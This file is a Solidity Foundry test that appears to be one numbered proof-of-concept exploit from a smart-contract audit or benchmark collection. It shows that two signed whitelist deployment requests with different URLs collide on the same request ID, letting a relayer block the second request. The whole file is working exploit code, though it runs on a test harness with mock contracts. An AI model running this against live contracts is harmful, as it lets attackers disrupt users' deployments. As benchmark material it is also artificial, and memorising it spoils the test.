// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L05_r1 is ExhibitHarness {
    uint256 internal constant SIGNER_PK = 0xA11CE;

    function _sign(bytes32 pid, string memory proposal, string memory url) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address signer = vm.addr(SIGNER_PK);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);
        nft.mint(signer, 1);

        bytes32 pid = keccak256("collision-project");
        string memory proposal = "base64proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        bytes memory sig1 = _sign(pid, proposal, url1);
        bytes memory sig2 = _sign(pid, proposal, url2);

        vm.prank(relayer);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsersWithSig(pid, proposal, address(0), url1, 1, sig1);

        vm.prank(relayer);
        (bool ok2, bytes memory ret) = address(blueprint).call(
            abi.encodeCall(
                blueprint.createAgentWithWhitelistUsersWithSig,
                (pid, proposal, address(0), url2, 1, sig2)
            )
        );
        assertTrue(ok2, "second whitelist request reverted instead of colliding");

        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "request ids did not collide");

        vm.prank(relayer);
        bool accepted = blueprint.submitDeploymentRequest(pid, req1);
        assertTrue(accepted, "first request not accepted");

        vm.prank(relayer);
        (bool ok3,) = address(blueprint).call(
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid, req2))
        );
        assertFalse(ok3, "second request was also accepted");
    }
}
